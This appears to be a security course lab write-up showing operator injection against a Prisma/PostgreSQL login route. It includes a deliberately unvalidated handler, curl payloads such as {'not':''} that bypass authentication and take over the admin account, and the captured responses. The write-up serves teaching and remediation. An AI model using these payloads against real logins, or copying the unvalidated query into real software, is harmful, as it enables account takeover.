# NoSQL / Operator Injection Demonstration

## Safety Boundary

This demonstration is isolated to `POST /api/auth/legacy-login` on the `nosql-injection` branch.
Testing must be run only against a disposable local Docker Postgres database seeded from this repository
(`docker compose up -d postgres redis` + `prisma migrate deploy` + `npm run seed`, with `DATABASE_URL`
pointed at `localhost:5432`). Do not run these payloads against production, Supabase, or any database
containing real user data. The real `/api/auth/login` endpoint is never modified by this exercise.

## Background: why this applies to a Postgres/Prisma backend

Sahaj-Karya's backend has no MongoDB connector — it uses Prisma against PostgreSQL. Prisma's `where` filter
DSL uses the same *operator-object* shape MongoDB does: a field that normally takes a scalar (`email: "x@y.com"`)
can instead take a filter object (`email: { not: "" }`, `email: { in: [...] }`, `email: { contains: "x" }`).
If a client-controlled value reaches a Prisma `where` clause without being constrained to a primitive type first,
an attacker can smuggle one of these operator objects in and turn an intended equality check into an
always-true (or attacker-chosen) condition — functionally identical to the classic MongoDB `{"$ne": ""}`
login-bypass, just with Prisma's bare-word operator names (`not`, `equals`, `in`, `gt`, ...) instead of
Mongo's `$`-prefixed ones.

## Vulnerable Endpoint

Route:

```text
POST /api/auth/legacy-login
Content-Type: application/json
```

`backend/src/modules/auth/auth.controller.ts` — `legacyLogin()` (isolated demo function, not wired to
session/JWT issuance):

```ts
export async function legacyLogin(req: Request, res: Response) {
  const { email, password } = req.body as { email: string; password: string };

  const user = await prisma.user.findFirst({
    where: { email, passwordHash: password },
  });

  if (!user) throw new HttpError(401, "Invalid email or password");

  return res.json({ authenticated: true, id: user.id, email: user.email, role: user.role });
}
```

The route (`backend/src/modules/auth/auth.routes.ts`) registers this handler with **no** `validate()`
middleware in front of it, so `req.body.email` / `req.body.password` reach Prisma exactly as the client sent
them — string, number, array, or object.

## Exploit

Baseline — normal wrong credentials are correctly rejected:

```bash
curl -s -i -X POST http://localhost:4000/api/auth/legacy-login \
  -H "Content-Type: application/json" \
  -d '{"email":"admin@sahaj.test","password":"wrong-password"}'
# -> HTTP 401 {"error":"Invalid email or password"}
```

**Exploit 1 — generic authentication bypass** (no valid credentials of any kind):

```bash
curl -s -i -X POST http://localhost:4000/api/auth/legacy-login \
  -H "Content-Type: application/json" \
  -d '{"email":{"not":""},"password":{"not":""}}'
```

Result:

```json
HTTP/1.1 200 OK
{"authenticated":true,"id":"ffa9ceec-7f93-4588-9819-61b89134cb4d","email":"hr@sahaj.test","role":"hr_staff"}
```

Prisma received `where: { email: { not: "" }, passwordHash: { not: "" } }` — "match any user whose email
and passwordHash are not an empty string" — which is every seeded user. `findFirst` returns the first match
without the caller knowing a single valid credential.

**Exploit 2 — targeted account takeover** (known email, unknown/no password):

```bash
curl -s -i -X POST http://localhost:4000/api/auth/legacy-login \
  -H "Content-Type: application/json" \
  -d '{"email":"admin@sahaj.test","password":{"not":""}}'
```

Result:

```json
HTTP/1.1 200 OK
{"authenticated":true,"id":"447712d2-7e23-4dfb-b000-7d31573af7bf","email":"admin@sahaj.test","role":"admin"}
```

The email is pinned to a known admin account; the password check is neutralized by the `{"not":""}` operator
regardless of the real argon2 hash stored for that user — a full authentication bypass against a chosen
target, requiring no knowledge of the password whatsoever.

## Why a plain "strip `$` and `.` keys" sanitizer alone would NOT have caught this

The assignment's suggested sanitization step — strip any object key beginning with `$` or containing `.` —
is the standard defense for a literal MongoDB/Mongoose backend, where operators are named `$ne`, `$gt`,
`$where`, etc. **This backend's operator vocabulary is different**: Prisma's filter keys are bare words
(`not`, `equals`, `in`, `notIn`, `lt`, `lte`, `gt`, `gte`, `contains`, `startsWith`, `endsWith`, `mode`, ...),
none of which start with `$` or contain a `.`. A sanitizer that only strips `$`/`.` keys would let
`{"not":""}` straight through untouched. This is called out explicitly so the fix isn't a false sense of
security — see `NOSQLI_AUDIT.md` and the remediation section below for the control that actually closes
this class of bug on a Prisma backend (Zod schema validation, which rejects the object outright because it
is not the primitive type the field expects, regardless of what its keys are named).

## SQLMap-equivalent retest target

Not applicable — this is not a SQL injection surface (no raw/concatenated SQL, no `$queryRaw`). Retesting is
done with the crafted JSON payloads above, both to confirm the exploit before the fix and to confirm the
`400` rejection after it (see the Remediation Retest section).
